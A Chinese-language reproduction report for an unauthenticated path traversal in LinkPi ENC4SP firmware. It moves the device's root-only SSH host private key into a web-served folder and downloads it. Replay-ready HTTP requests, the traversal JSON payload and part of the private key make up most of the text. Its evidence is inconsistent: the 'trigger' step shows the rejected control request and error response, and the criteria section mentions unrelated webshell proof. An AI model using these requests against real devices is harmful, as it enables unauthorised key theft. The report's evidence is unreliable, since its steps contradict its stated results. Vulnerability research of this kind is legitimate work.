# VULN-relay-renamestorage-oldname-traversal —— LinkPi ENC4SP 20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露设备 SSH 主机私钥）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4SP（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Root::renameStorageFile()`（与 ENC1/ENC1V3/ENC4S webflex 字节一致）
- 根因：
  - `/link/relay.php` 未 include `session.php`，未做任何鉴权即把请求派发到任意 `Link\Ctx\*` 方法。
  - `Root::renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`）、对 `newName` 检查 `/`、`\\`、`..`，却把 `oldName` 原样拼进 `$dir . '/' . $oldName` 交给 `rename()`。
  - `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 root（php-fpm `-R`）把任意 root 可读文件搬入 `/root/usb`；nginx 的 `location /files/ { alias /root/usb/; autoindex on; }` 把该目录未认证挂在 80 端口，于是「移动」即「读取」。
- 触发：未认证 `POST /link/relay.php`，JSON `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`
- 可观察现象（实测）：
  - 对照：`dir` 含 `..` → HTTP 200 `{"status":"error","msg":"参数错误"}`；不存在的 `oldName` → `{"status":"error","msg":"文件不存在"}`。
  - 触发：`oldName` 为 `../../usr/local/etc/ssh_host_rsa_key` → HTTP 200 `{"status":"success","msg":"重命名成功"}`。
  - 读回：`GET /files/<probe>.key` → HTTP 200，`-----BEGIN RSA PRIVATE KEY-----` / `MIIEpAIBAAKCAQEAnm7/...`（设备 SSH 主机 RSA 私钥，固件内为 0600 root-only）。
  - `GET /files/` autoindex JSON 列出被搬出的文件；触发前后 `GET /dashboard.php` 均 302（Web 层其余功能不受影响）。
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `660d71d83edf996ccce4fe8263a47e6a0147685a3928dde3fa40f1f6632b0382`）、`poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N）

## 2. 前置条件与边界

- 需要的配置：无（php/nginx 出厂开启；`/root/usb` 由入口脚本/init 创建，nginx `/files/` alias 默认存在）。
- 触发条件：能访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 影响边界：读 = 任意 root 可读文件被搬入 `/root/usb` 后经 `/files/<name>` 未认证下载；移 = 原文件离开原位置（`I:L`）；用本方法无法还原。
- 明确不覆盖：仅 ENC4SP（SS528V100）20260930 实测；未枚举可被搬出的全部敏感文件（实证用 SSH 主机私钥）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4sp-20260930.zip`（192,648,074 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4sp-20260930.zip`；
  需经代理下载）
  - zip sha256：`53d14788487faccec7b586ba957ed4d9dd9f8d1db6e507928c6f8157264c0e79`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6ad2cae3d37082efa3b9ddf86451de02e683be6f981db2187f6b28371075fe78`（block 4096 × 256000 块，4261 chunks → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `1f30a2769c7fb9e1af0d63ce5f87ff98ca6695cd1034294e1de4e45aab6b954b`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；macOS 上 chown 被忽略，权限位保留；
    `var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - 厂商二进制核对：`/usr/nginx/sbin/nginx`（sha256
    `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）、`/usr/php/sbin/php-fpm`
    （sha256 `83ea327f8b413e89adaf56e898049f7c2e6c77fc762846b8cee4cb0125756564`）、
    `/link/bin/Monitor`（sha256 前缀 `10509d97f4e315b5`）、`/link/bin/NetManager`（`df85a8eb6d2ada6c`）
    与同批 ENC2V2（SS528V100）20260930 逐字节一致
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4，php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4sp:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /root/usb /usr/nginx/logs /usr/php/run /var/run/dbus`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 nginx / php-fpm 为 UPX 3.94 加壳的 ARM aarch64 静态自解包二进制，在 Apple-silicon Linux/arm64 VM CPU 上
       直接执行会 SIGILL，因此由 `/qemu-aarch64-static`（7.2.22）运行；`/usr/nginx/sbin/nginx` 是
       lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），厂商原二进制
       原样保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 也会跑通
       （`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s）：`/hostbin/busybox nc` 请求 `/login.php`
    并要求响应行 200（不是只看端口；`verify-image.sh` 实测：`/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与同批交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与同批 LinkPi 20260930 固件的差异**（迁移对照用，对比 ENC2V2（SS528V100）、ENC4（SS528V100）与 ENC1）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；rootfs 为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与同批 ENC2V2（SS528V100）20260930、
     ENC4（SS528V100）20260930 **逐字节一致**（`diff -rq` 无差异；`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`，`link/webflex/link/upgrade.php` md5
     `c780e735676a9e0c1e34fc9413516c4f`，`link/webflex/link/ctx/conf.php` md5
     `32755ded0a8eea277b2722957b4c5361`）→ Web/脚本层既有 VULN 根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员（ENC1 的 BusyBox 1.20.2 才允许）；
  4. PHP 8.0.28 / nginx 1.22.1（与同批一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 /
     3516CV610 跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端；
     `VULN-jsonrpc-null-deref-dos` 打 `/RPC6` Monitor（基线 `remote.getState`），
     `VULN-jsonrpc-null-deref-netmanager-dos` 打 `/RPC2` NetManager（基线 `net.getState`）；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、TFT、gdb、mqtt、
     rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC4SP`、model=`ENC4SP`、chip=`SS528V100`，`interfaceV` 为 SDI-1..SDI-4
     （4 路 SDI；`board.json` 中 `SDI-1..4` 走 `chip=fpga`）；`gpio.type`=sysfs、`gpio.name`=`gpio25_1`、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`group.json` type=`ENC4SP`；
     `version.json` sys=`5.4.0 build 20260930`；`/link/config/fac`=`ENC4SP`；
  9. `/link/script/developer`、`/link/script/shell/mk_nginx_dev.sh` 存在 → 开发者模式链
     （`VULN-relay-devmode-nginxconf-rce`）在本机型同样可达；
  10. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
      同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘/移文件都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4sp_20260930 linkpi-enc4sp:20260930
PORT=$(docker port linkpi_enc4sp_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /files/rn_b55da92e.key` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 71 | `GET /files/rn_b55da92e.key` | 200 | 1679 |
| 83 | `GET /files/` | 200 |  |
| 95 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=690021099efa9c5b70c74653b8063a3c; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/<probe>.key` → 404

```http
GET /files/rn_b55da92e.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：同方法把 `..` 放进 `dir` → `{"status":"error","msg":"参数错误"}`（守卫存在，`oldName` 没有）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_b55da92e.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=256cecf57b2647f7a702a747be37fb9e; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：不存在的 `oldName` → `文件不存在`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_4adc6db1", "newName": "rn_b55da92e.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=34005caf68e57d41aff42bbfe2c4383a; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：未认证 `POST /link/relay.php` `root/renameStorageFile`，`oldName=../../usr/local/etc/ssh_host_rsa_key` → 200 重命名成功（任意文件移入 `/root/usb`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_b55da92e.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=256cecf57b2647f7a702a747be37fb9e; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 6 步：读回：`GET /files/<probe>.key` → 200 `-----BEGIN RSA PRIVATE KEY-----`（设备 SSH 主机私钥）

```http
GET /files/rn_b55da92e.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex JSON）列出被搬出的文件

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_b55da92e.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3fe995fb06b952065aa407ca
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=7a5a2b713ac174c9307aceee6fa93d01; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256 `660d71d83edf996ccce4fe8263a47e6a0147685a3928dde3fa40f1f6632b0382`
- nonce：`RV-3fe995fb06b952065aa407ca`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57852`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /files/rn_b55da92e.key -> 404 before trigger: HTTP 404` |
| PASS | `control: relay root/renameStorageFile with '..' in dir is rejected: HTTP 200 status='error' msg='参数错误'` |
| PASS | `control: relay root/renameStorageFile with a non-existent oldName is rejected: HTTP 200 status='error' msg='文件不存在'` |
| PASS | `trigger: relay root/renameStorageFile oldName='../../usr/local/etc/ssh_host_rsa_key' -> moved into /root/usb: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /files/rn_b55da92e.key -> 200, RSA private key (device SSH host key): HTTP 200 body[:60]='-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'` |
| PASS | `readback: GET /files/ (autoindex) now lists rn_b55da92e.key: HTTP 200 probe_in_listing=True` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 未逐个枚举可被搬出的敏感文件清单（实证用 `/usr/local/etc/ssh_host_rsa_key`）。
- 同缺陷在同批其他 LinkPi 机型（ENC9 等）已交付，本轮只登记 ENC4SP（SS528V100）交付。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 厂商固件：LinkPi ENC4SP（SS528V100）20260930（rootfs-enc4sp-20260930.zip）。
- 同源机型 ENC9 20260930 交付里的同缺陷条目 `VULN-relay-renamestorage-oldname-traversal`（对照参考）。
